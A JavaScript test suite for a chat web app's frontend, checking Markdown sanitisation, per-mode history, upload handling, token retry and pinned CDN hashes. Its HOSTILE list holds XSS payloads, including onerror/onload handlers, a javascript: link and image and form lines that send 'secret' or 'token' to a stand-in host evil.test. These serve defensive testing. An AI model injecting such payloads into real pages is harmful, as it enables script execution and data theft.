import assert from 'node:assert/strict';
import { createHash } from 'node:crypto';
import { readFileSync } from 'node:fs';
import { test } from 'node:test';
import { JSDOM, VirtualConsole } from 'jsdom';

const root = new URL('../../', import.meta.url);
const read = (path) => readFileSync(new URL(path, root), 'utf8');
const html = read('frontend/index.html');
// The same builds that index.html loads from the CDN.
const scripts = [
  'node_modules/@highlightjs/cdn-assets/highlight.min.js',
  'node_modules/marked/lib/marked.umd.js',
  'node_modules/dompurify/dist/purify.min.js',
  'frontend/app.js',
].map(read);

const tick = () => new Promise((resolve) => setTimeout(resolve, 0));

function deferred() {
  let resolve;
  const promise = new Promise((done) => { resolve = done; });
  return { promise, resolve };
}

function reply(body, status = 200) {
  return { ok: status < 400, status, json: async () => body };
}

async function load(handler = () => reply({})) {
  const dom = new JSDOM(html, {
    url: 'http://localhost:8000/',
    runScripts: 'outside-only',
    virtualConsole: new VirtualConsole(),
  });
  const { window } = dom;
  const calls = [];
  const alerts = [];
  window.alert = (message) => alerts.push(message);
  window.prompt = () => null;
  window.fetch = async (url, options = {}) => {
    const path = new URL(url).pathname;
    if (path === '/api/documents') return reply({ coding: null, novel: null, manga: null });
    calls.push({ path, options });
    return handler(path, options, calls.length);
  };
  scripts.forEach((source) => window.eval(source));
  await tick();
  const $ = (selector) => window.document.querySelector(selector);
  const send = async (text) => {
    $('#chat-input').value = text;
    $('#send-btn').click();
    await tick();
  };
  const switchTo = (mode) => $(`.mode-btn[data-mode="${mode}"]`).click();
  const upload = async (name = 'a.pdf') => {
    const file = new window.File(['%PDF-'], name, { type: 'application/pdf' });
    Object.defineProperty($('#pdf-upload'), 'files', { configurable: true, value: [file] });
    $('#pdf-upload').dispatchEvent(new window.Event('change'));
    await tick();
  };
  const body = (index) => JSON.parse(calls[index].options.body);
  return { window, $, send, switchTo, upload, calls, alerts, body };
}

const HOSTILE = [
  '<img src=x onerror="window.pwned=1">',
  '<script>window.pwned=1</script>',
  '[click](javascript:window.pwned=1)',
  '![leak](https://evil.test/?q=secret)',
  '<iframe src="https://evil.test"></iframe>',
  '<svg onload="window.pwned=1"></svg>',
  '<form action="https://evil.test"><input name="token"></form>',
  '<a href="https://ok.test" onclick="window.pwned=1" id="chat-box" class="copy-btn">ok</a>',
  '<div style="position:fixed;inset:0">overlay</div>',
  '```<img src=x onerror=1>\ncode\n```',
  '```js\n</code></pre><img src=x onerror="window.pwned=1">\n```',
].join('\n\n');

test('assistant Markdown is sanitised', async () => {
  const app = await load(() => reply({ answer: HOSTILE, sources: [] }));
  await app.send('hi');
  const log = app.$('.mode-log');
  assert.equal(log.querySelectorAll('img, script, iframe, svg, form, input').length, 0);
  assert.equal(log.querySelectorAll('[onerror], [onclick], [onload], [style], [id]').length, 0);
  assert.equal(log.querySelectorAll('a[href^="javascript:"]').length, 0);
  const link = log.querySelector('a[href="https://ok.test"]');
  assert.equal(link.rel, 'noopener noreferrer');
  assert.equal(link.className, '');
  assert.equal(app.window.pwned, undefined);
});

test('user input and server errors are shown as text', async () => {
  const app = await load(() => reply({ error: '<img src=x onerror=1>' }, 502));
  await app.send('<b onmouseover=1>bold</b>');
  assert.equal(app.$('.user-msg .plain-text').textContent, '<b onmouseover=1>bold</b>');
  assert.equal(app.window.document.querySelectorAll('.mode-log img, .mode-log b').length, 0);
});

test('code blocks keep highlighting and a working copy button', async () => {
  const app = await load(() => reply({ answer: '```python\nprint("<x>")\n```' }));
  const copied = [];
  Object.defineProperty(app.window.navigator, 'clipboard', {
    value: { writeText: async (text) => copied.push(text) },
  });
  await app.send('code');
  assert.equal(app.$('.lang-label').textContent, 'python');
  assert.ok(app.$('code.hljs span'));
  app.$('.copy-btn').click();
  await tick();
  assert.deepEqual(copied, ['print("<x>")\n']);
});

test('a late answer stays in the mode that asked for it', async () => {
  const slow = deferred();
  const app = await load(() => slow.promise);
  await app.send('coding question');
  app.switchTo('novel');
  assert.equal(app.$('#send-btn').disabled, false);
  slow.resolve(reply({ answer: 'coding answer', sources: [3] }));
  await tick();
  assert.doesNotMatch(app.$('#chat-box').textContent, /coding answer|coding question/);
  app.switchTo('coding');
  assert.match(app.$('#chat-box').textContent, /coding answer/);
  assert.match(app.$('.sources').textContent, /: 3$/);
  assert.equal(app.window.document.querySelectorAll('.loading').length, 0);
});

test('only one question per mode is in flight', async () => {
  const slow = deferred();
  const app = await load(() => slow.promise);
  await app.send('one');
  await app.send('two');
  assert.equal(app.calls.length, 1);
  assert.equal(app.$('#chat-input').value, 'two');
});

test('history stays within the backend limits and is per mode', async () => {
  const app = await load(() => reply({ answer: '😀'.repeat(25000) }));
  for (let i = 0; i < 13; i += 1) await app.send(`q${i}`);
  const sent = app.body(12).history;
  assert.equal(sent.length, 20);
  assert.equal(sent[0].content, 'q2');
  assert.equal(Array.from(sent[1].content).length, 20000);
  app.switchTo('manga');
  await app.send('manga question');
  assert.deepEqual(app.body(13).history, []);
});

test('over-long messages are not sent', async () => {
  const app = await load();
  await app.send('a'.repeat(4001));
  assert.equal(app.calls.length, 0);
  assert.match(app.alerts[0], /4000/);
});

test('a successful upload clears context for later questions', async () => {
  const app = await load((path) => (
    path === '/api/upload' ? reply({ message: 'Processed <b>a.pdf</b>' }) : reply({ answer: 'ok' })
  ));
  await app.send('about the old file');
  await app.upload();
  await app.send('about the new file');
  assert.deepEqual(app.body(2).history, []);
  assert.equal(app.$('#success-text').textContent, 'Processed <b>a.pdf</b>');
});

for (const outcome of ['answer', 'error']) {
  test(`a stale ${outcome} is discarded after the document is replaced`, async () => {
    const slow = deferred();
    const app = await load((path, _options, count) => {
      if (path === '/api/upload') return reply({ message: 'Processed a.pdf' });
      return count === 1 ? slow.promise : reply({ answer: 'new answer' });
    });
    // The first request is in flight while history is still empty.
    await app.send('about the old file');
    await app.upload();
    slow.resolve(outcome === 'answer'
      ? reply({ answer: 'old answer', sources: [9] })
      : reply({ error: 'old failure' }, 502));
    await tick();

    const text = app.$('#chat-box').textContent;
    assert.doesNotMatch(text, /old answer|old failure|Error/);
    assert.equal(app.window.document.querySelectorAll('.loading, .sources').length, 0);
    assert.match(text, /Earlier context was cleared/);
    assert.equal(app.$('#send-btn').disabled, false);

    await app.send('about the new file');
    assert.deepEqual(app.body(2).history, []);
    assert.match(app.$('#chat-box').textContent, /new answer/);
    await app.send('follow up');
    assert.deepEqual(app.body(3).history.map((m) => m.content), ['about the new file', 'new answer']);
  });
}

test('a failed upload keeps the conversation and its in-flight answer', async () => {
  const slow = deferred();
  const app = await load((path) => (
    path === '/api/upload' ? reply({ error: 'bad' }, 415) : slow.promise
  ));
  await app.send('question');
  await app.upload();
  slow.resolve(reply({ answer: 'still valid' }));
  await tick();
  assert.match(app.$('#chat-box').textContent, /still valid/);
});

test('upload status belongs to its own mode and failures are reported', async () => {
  const slow = deferred();
  const app = await load(() => slow.promise);
  await app.upload();
  assert.equal(app.$('#upload-status').classList.contains('hidden'), false);
  app.switchTo('novel');
  assert.equal(app.$('#upload-status').classList.contains('hidden'), true);
  slow.resolve(reply({ error: 'The file is too large.' }, 413));
  await tick();
  assert.match(app.alerts[0], /coding.*too large/);
  app.switchTo('coding');
  assert.equal(app.$('#upload-status').classList.contains('hidden'), true);
  await app.upload('notes.txt');
  assert.equal(app.calls.length, 1);
});

test('a 401 prompts for a token and retries with it', async () => {
  const app = await load((_path, options) => (
    options.headers.Authorization === 'Bearer sesame'
      ? reply({ answer: 'in' })
      : reply({ error: 'Authentication required.' }, 401)
  ));
  app.window.prompt = () => 'sesame';
  await app.send('hello');
  assert.equal(app.calls.length, 2);
  assert.match(app.$('#chat-box').textContent, /in/);
});

test('CDN assets are pinned and match the tested packages', () => {
  const tags = [...html.matchAll(/(?:src|href)="(https:\/\/cdn[^"]+)"\s+integrity="sha384-([^"]+)"/g)];
  assert.equal(tags.length, 5);
  assert.equal([...html.matchAll(/"https:\/\/cdn[^"]+"/g)].length, 5);
  for (const [, url, expected] of tags) {
    const [, name, version, path] = /npm\/((?:@[^/]+\/)?[^@]+)@([\d.]+)\/(.+)$/.exec(url);
    assert.equal(JSON.parse(read(`node_modules/${name}/package.json`)).version, version);
    const actual = createHash('sha384')
      .update(readFileSync(new URL(`node_modules/${name}/${path}`, root)))
      .digest('base64');
    assert.equal(actual, expected, url);
  }
});
